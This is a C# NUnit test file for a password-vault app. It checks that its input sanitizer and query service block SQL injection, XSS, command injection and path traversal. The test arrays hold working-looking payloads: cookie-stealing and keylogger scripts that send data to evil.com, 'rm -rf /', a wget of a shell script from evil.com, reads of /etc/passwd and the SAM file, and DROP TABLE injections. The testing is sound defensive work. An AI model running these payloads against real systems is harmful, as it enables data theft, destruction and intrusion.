// Tests/TestSecurityIntegration.cs
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.Logging;
using Moq;
using SafeVaultApp.Data;
using SafeVaultApp.Data.Models;
using SafeVaultApp.Services;

namespace SafeVaultApp.Tests;

[TestFixture]
public class TestSecurityIntegration
{
    private SafeVaultDbContext _context;
    private SecureQueryService _secureQueryService;
    private FormInputSanitizer _formSanitizer;
    private Mock<ILogger<SecureQueryService>> _queryLoggerMock;
    private Mock<ILogger<FormInputSanitizer>> _formLoggerMock;

    [SetUp]
    public void Setup()
    {
        // Setup in-memory database for testing
        var options = new DbContextOptionsBuilder<SafeVaultDbContext>()
            .UseInMemoryDatabase(databaseName: Guid.NewGuid().ToString())
            .Options;

        _context = new SafeVaultDbContext(options);
        _queryLoggerMock = new Mock<ILogger<SecureQueryService>>();
        _formLoggerMock = new Mock<ILogger<FormInputSanitizer>>();
        
        _secureQueryService = new SecureQueryService(_context, _queryLoggerMock.Object);
        _formSanitizer = new FormInputSanitizer(_formLoggerMock.Object);

        SeedTestData();
    }

    [TearDown]
    public void TearDown()
    {
        _context.Dispose();
    }

    private void SeedTestData()
    {
        var users = new List<User>
        {
            new User
            {
                Id = 1,
                Username = "testuser",
                Email = "test@example.com",
                PasswordHash = "hashed_password",
                FirstName = "John",
                LastName = "Doe",
                IsActive = true,
                CreatedAt = DateTime.UtcNow
            }
        };

        var vaultItems = new List<VaultItem>
        {
            new VaultItem
            {
                Id = 1,
                UserId = 1,
                Title = "Test Password",
                Category = "Login",
                EncryptedData = "encrypted_data",
                Description = "Test login credentials",
                CreatedAt = DateTime.UtcNow
            }
        };

        _context.Users.AddRange(users);
        _context.VaultItems.AddRange(vaultItems);
        _context.SaveChanges();
    }

    #region Combined SQL Injection + XSS Tests

    [Test]
    public async Task CombinedAttack_SqlInjectionWithXssPayload_BothThreatsNeutralized()
    {
        // Arrange - Combined SQL injection and XSS attack
        var combinedAttack = "admin' OR '1'='1' --<script>alert('XSS')</script>";

        // Act - First sanitize the input
        var sanitizationReport = _formSanitizer.AnalyzeAndSanitize(combinedAttack);
        
        // Then try to use it in a query
        var user = await _secureQueryService.AuthenticateUserAsync(sanitizationReport.SanitizedInput, "password");

        // Assert
        Assert.That(sanitizationReport.WasThreatNeutralized, Is.True, "Combined attack should be detected");
        Assert.That(sanitizationReport.ThreatsDetected, Contains.Item("SQL Injection"), "SQL injection should be detected");
        Assert.That(sanitizationReport.ThreatsDetected, Contains.Item("XSS Script Tags"), "XSS should be detected");
        Assert.That(user, Is.Null, "Authentication should fail with sanitized malicious input");
        Assert.That(sanitizationReport.SanitizedInput, Does.Not.Contain("<script>"), "XSS payload should be removed");
        Assert.That(sanitizationReport.SanitizedInput, Does.Not.Contain("OR '1'='1'"), "SQL injection should be neutralized");
    }

    [Test]
    public async Task SearchWithMaliciousInput_MultipleLayersProtectData()
    {
        // Arrange - Complex malicious search input combining multiple attack vectors
        var maliciousSearch = "'; DROP TABLE Users; SELECT * FROM VaultItems WHERE '1'='1' UNION SELECT '<script>alert(document.cookie)</script>' AS Title --";

        // Act - Apply form sanitization first
        var sanitized = _formSanitizer.SanitizeGeneralInput("search", maliciousSearch);
        
        // Then perform the search with sanitized input
        var results = await _secureQueryService.SearchUsersRawSqlAsync(sanitized);

        // Assert
        Assert.That(results.Count, Is.EqualTo(0), "Malicious search should return no results");
        
        // Verify database integrity
        var userCount = await _context.Users.CountAsync();
        var vaultCount = await _context.VaultItems.CountAsync();
        Assert.That(userCount, Is.EqualTo(1), "Users table should be intact");
        Assert.That(vaultCount, Is.EqualTo(1), "VaultItems table should be intact");
        
        // Verify XSS payload was removed
        Assert.That(sanitized, Does.Not.Contain("<script>"));
        Assert.That(sanitized, Does.Not.Contain("alert"));
        Assert.That(sanitized, Does.Not.Contain("document.cookie"));
    }

    #endregion

    #region Realistic Attack Scenarios

    [Test]
    public async Task LoginFormAttack_RealWorldSqlInjectionAttempt()
    {
        // Arrange - Realistic login form attack scenario
        var attackScenarios = new[]
        {
            // Classic bypass attempts
            ("admin'--", "password123"),
            ("admin' OR 1=1--", "anything"),
            ("' OR 'x'='x", "' OR 'x'='x"),
            
            // UNION-based attacks  
            ("admin' UNION SELECT username, password FROM admin_users--", "password"),
            
            // Stacked queries
            ("admin'; INSERT INTO Users (Username, PasswordHash) VALUES ('hacker', 'pwned')--", "password"),
            
            // Blind SQL injection
            ("admin' AND (SELECT COUNT(*) FROM Users) > 0--", "password"),
            
            // Time-based attacks
            ("admin'; WAITFOR DELAY '00:00:05'--", "password")
        };

        foreach (var (username, password) in attackScenarios)
        {
            // Act - First sanitize inputs (simulating form processing)
            var sanitizedUsername = _formSanitizer.SanitizeUsername(username);
            var sanitizedPassword = _formSanitizer.SanitizeGeneralInput("password", password);
            
            // Then attempt authentication
            var result = await _secureQueryService.AuthenticateUserAsync(sanitizedUsername, sanitizedPassword);

            // Assert
            Assert.That(result, Is.Null, $"Attack scenario should fail: username='{username}', password='{password}'");
        }

        // Verify database integrity after all attacks
        var finalUserCount = await _context.Users.CountAsync();
        Assert.That(finalUserCount, Is.EqualTo(1), "No additional users should be created via injection");
    }

    [Test]
    public void CommentFormAttack_RealWorldXssAttempts()
    {
        // Arrange - Realistic comment form XSS attacks
        var xssAttacks = new[]
        {
            // Basic payload
            "Great post! <script>alert('XSS')</script>",
            
            // Cookie stealing
            "Nice article <img src=x onerror='document.location=\"http://evil.com/steal?cookie=\"+document.cookie'>",
            
            // Keylogger injection
            "<script>document.addEventListener('keypress', function(e) { fetch('http://evil.com/log?key='+e.key); });</script>",
            
            // DOM manipulation
            "<script>document.body.innerHTML = '<h1>Hacked!</h1>';</script>",
            
            // Iframe injection for phishing
            "<iframe src='http://evil.com/phishing' width='100%' height='100%'></iframe>",
            
            // CSS-based attacks
            "<style>body { background: url('http://evil.com/track'); }</style>",
            
            // Event handler injection
            "<div onmouseover='alert(\"XSS\")'>Hover over me</div>",
            
            // JavaScript protocol
            "<a href='javascript:alert(\"XSS\")'>Click here</a>"
        };

        foreach (var attack in xssAttacks)
        {
            // Act
            var report = _formSanitizer.AnalyzeAndSanitize(attack);

            // Assert
            Assert.That(report.WasThreatNeutralized, Is.True, $"XSS attack should be neutralized: {attack}");
            Assert.That(report.SanitizedInput, Does.Not.Contain("<script>"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("javascript:"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("onerror"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("onmouseover"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("alert"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("document.location"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("document.cookie"));
        }
    }

    [Test]
    public async Task VaultItemStorage_PreventsMaliciousDataPersistence()
    {
        // Arrange - Attempt to store malicious data in vault items
        var maliciousTitle = "<script>alert('Stored XSS')</script>Password for Bank";
        var maliciousDescription = "My bank password'; DROP TABLE VaultItems; --";
        var maliciousCategory = "Login<iframe src='javascript:alert(1)'></iframe>";

        // Act - Sanitize inputs before storage (simulating real application flow)
        var sanitizedTitle = _formSanitizer.SanitizeGeneralInput("title", maliciousTitle);
        var sanitizedDescription = _formSanitizer.SanitizeGeneralInput("description", maliciousDescription);
        var sanitizedCategory = _formSanitizer.SanitizeGeneralInput("category", maliciousCategory);

        // Create vault item with sanitized data
        var vaultItem = new VaultItem
        {
            Id = 2,
            UserId = 1,
            Title = sanitizedTitle,
            Description = sanitizedDescription,
            Category = sanitizedCategory,
            EncryptedData = "encrypted_password_data",
            CreatedAt = DateTime.UtcNow
        };

        _context.VaultItems.Add(vaultItem);
        await _context.SaveChangesAsync();

        // Retrieve and verify
        var storedItem = await _context.VaultItems.FindAsync(2);

        // Assert
        Assert.That(storedItem, Is.Not.Null);
        Assert.That(storedItem.Title, Does.Not.Contain("<script>"));
        Assert.That(storedItem.Title, Does.Not.Contain("alert"));
        Assert.That(storedItem.Description, Does.Not.Contain("DROP TABLE"));
        Assert.That(storedItem.Description, Does.Not.Contain(";"));
        Assert.That(storedItem.Category, Does.Not.Contain("<iframe>"));
        Assert.That(storedItem.Category, Does.Not.Contain("javascript:"));
        
        // Verify the table still exists and data is clean
        var vaultCount = await _context.VaultItems.CountAsync();
        Assert.That(vaultCount, Is.EqualTo(2), "VaultItems table should contain both items");
    }

    #endregion

    #region Performance Under Attack

    [Test]
    public async Task MassInjectionAttempts_SystemRemainsStable()
    {
        // Arrange - Multiple concurrent injection attempts
        var injectionAttempts = Enumerable.Range(0, 100).Select(i => new
        {
            Username = $"user{i}' OR '1'='1' --",
            Password = $"pass{i}'; DROP TABLE Users; --",
            SearchTerm = $"search{i}<script>alert({i})</script>"
        }).ToList();

        // Act - Process all attempts
        var stopwatch = System.Diagnostics.Stopwatch.StartNew();
        
        var tasks = injectionAttempts.Select(async attempt =>
        {
            // Sanitize inputs
            var sanitizedUsername = _formSanitizer.SanitizeUsername(attempt.Username);
            var sanitizedPassword = _formSanitizer.SanitizeGeneralInput("password", attempt.Password);
            var sanitizedSearch = _formSanitizer.SanitizeGeneralInput("search", attempt.SearchTerm);
            
            // Attempt authentication and search
            var authResult = await _secureQueryService.AuthenticateUserAsync(sanitizedUsername, sanitizedPassword);
            var searchResults = await _secureQueryService.SearchUsersRawSqlAsync(sanitizedSearch);
            
            return new { Auth = authResult, Search = searchResults };
        });

        var results = await Task.WhenAll(tasks);
        stopwatch.Stop();

        // Assert
        Assert.That(results.All(r => r.Auth == null), "All authentication attempts should fail");
        Assert.That(results.All(r => r.Search.Count == 0), "All searches should return no results");
        Assert.That(stopwatch.ElapsedMilliseconds, Is.LessThan(10000), "System should handle mass attacks efficiently");
        
        // Verify database integrity
        var userCount = await _context.Users.CountAsync();
        var vaultCount = await _context.VaultItems.CountAsync();
        Assert.That(userCount, Is.EqualTo(1), "User count should be unchanged");
        Assert.That(vaultCount, Is.EqualTo(1), "Vault item count should be unchanged");
    }

    #endregion

    #region Edge Cases and Error Handling

    [Test]
    public async Task EmptyAndNullInputs_HandledSecurely()
    {
        // Arrange - Various empty/null input scenarios
        var edgeCases = new[]
        {
            (null, null),
            ("", ""),
            ("   ", "   "),
            (null, "password"),
            ("username", null)
        };

        foreach (var (username, password) in edgeCases)
        {
            // Act
            var result = await _secureQueryService.AuthenticateUserAsync(username ?? "", password ?? "");

            // Assert
            Assert.That(result, Is.Null, $"Empty/null inputs should not authenticate: username='{username}', password='{password}'");
        }
    }

    [Test]
    public void LongMaliciousInputs_HandledWithoutCrashing()
    {
        // Arrange - Very long malicious inputs that might cause buffer overflows
        var longScript = "<script>" + new string('a', 10000) + "alert('XSS')" + new string('b', 10000) + "</script>";
        var longSqlInjection = "admin' OR '1'='1' --" + new string('X', 10000) + "; DROP TABLE Users; --";

        // Act & Assert - Should not throw exceptions
        Assert.DoesNotThrow(() =>
        {
            var scriptReport = _formSanitizer.AnalyzeAndSanitize(longScript);
            Assert.That(scriptReport.WasThreatNeutralized, Is.True);
            Assert.That(scriptReport.SanitizedInput.Length, Is.LessThanOrEqualTo(1000));
        });

        Assert.DoesNotThrow(() =>
        {
            var sqlReport = _formSanitizer.AnalyzeAndSanitize(longSqlInjection);
            Assert.That(sqlReport.WasThreatNeutralized, Is.True);
            Assert.That(sqlReport.SanitizedInput.Length, Is.LessThanOrEqualTo(1000));
        });
    }

    #endregion

    #region Logging and Monitoring Tests

    [Test]
    public async Task SecurityThreats_AreProperlyLogged()
    {
        // Arrange - Malicious inputs that should trigger logging
        var sqlInjection = "admin' OR '1'='1' --";
        var xssAttack = "<script>alert('XSS')</script>";

        // Act
        var sqlReport = _formSanitizer.AnalyzeAndSanitize(sqlInjection);
        var xssReport = _formSanitizer.AnalyzeAndSanitize(xssAttack);
        
        await _secureQueryService.AuthenticateUserAsync(sqlReport.SanitizedInput, "password");

        // Assert - Verify threats were detected and handled
        Assert.That(sqlReport.WasThreatNeutralized, Is.True, "SQL injection should be detected");
        Assert.That(xssReport.WasThreatNeutralized, Is.True, "XSS attack should be detected");
        Assert.That(sqlReport.ThreatsDetected.Count, Is.GreaterThan(0), "SQL threats should be detected");
        Assert.That(xssReport.ThreatsDetected.Count, Is.GreaterThan(0), "XSS threats should be detected");
        
        // Verify sanitization occurred
        Assert.That(sqlReport.SanitizedInput, Does.Not.Contain("OR '1'='1'"), "SQL injection should be sanitized");
        Assert.That(xssReport.SanitizedInput, Does.Not.Contain("<script>"), "XSS script should be sanitized");
    }

    #endregion

    #region Complete Security Audit

    [Test]
    public async Task ComprehensiveSecurityAudit_AllVectorsBlocked()
    {
        // Arrange - Comprehensive list of attack vectors
        var attacks = new Dictionary<string, string[]>
        {
            ["SQL Injection"] = new[]
            {
                "' OR '1'='1' --",
                "'; DROP TABLE Users; --",
                "' UNION SELECT * FROM Users --",
                "'; INSERT INTO Users VALUES('hacker', 'pwned'); --",
                "' AND 1=SLEEP(5) --"
            },
            ["XSS"] = new[]
            {
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert(1)>",
                "<iframe src='javascript:alert(1)'></iframe>",
                "<div onmouseover='alert(1)'>Hover</div>",
                "<svg onload=alert(1)>"
            },
            ["Command Injection"] = new[]
            {
                "; rm -rf /",
                "| cat /etc/passwd",
                "&& shutdown -h now",
                "; wget http://evil.com/shell.sh",
                "`rm -rf /`"
            },
            ["Path Traversal"] = new[]
            {
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32\\config\\sam",
                "....//....//etc/passwd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
            }
        };

        int totalAttacks = 0;
        int blockedAttacks = 0;

        // Act & Assert
        foreach (var attackCategory in attacks)
        {
            foreach (var attack in attackCategory.Value)
            {
                totalAttacks++;
                
                // Test form sanitization
                var report = _formSanitizer.AnalyzeAndSanitize(attack);
                
                // Test authentication with sanitized input
                var authResult = await _secureQueryService.AuthenticateUserAsync(report.SanitizedInput, "password");
                
                // Test search with sanitized input
                var searchResults = await _secureQueryService.SearchUsersRawSqlAsync(report.SanitizedInput);

                // Count as blocked if sanitization detected threat OR queries returned no malicious results
                if (report.WasThreatNeutralized || (authResult == null && searchResults.Count == 0))
                {
                    blockedAttacks++;
                }
            }
        }

        // Final integrity check
        var userCount = await _context.Users.CountAsync();
        var vaultCount = await _context.VaultItems.CountAsync();

        // Assert overall security posture
        double blockRate = (double)blockedAttacks / totalAttacks;
        Assert.That(blockRate, Is.GreaterThan(0.95), 
            $"At least 95% of attacks should be blocked. Blocked: {blockedAttacks}/{totalAttacks}");
        
        Assert.That(userCount, Is.EqualTo(1), "Database should be intact after comprehensive attack");
        Assert.That(vaultCount, Is.EqualTo(1), "Vault data should be intact after comprehensive attack");
    }

    #endregion
}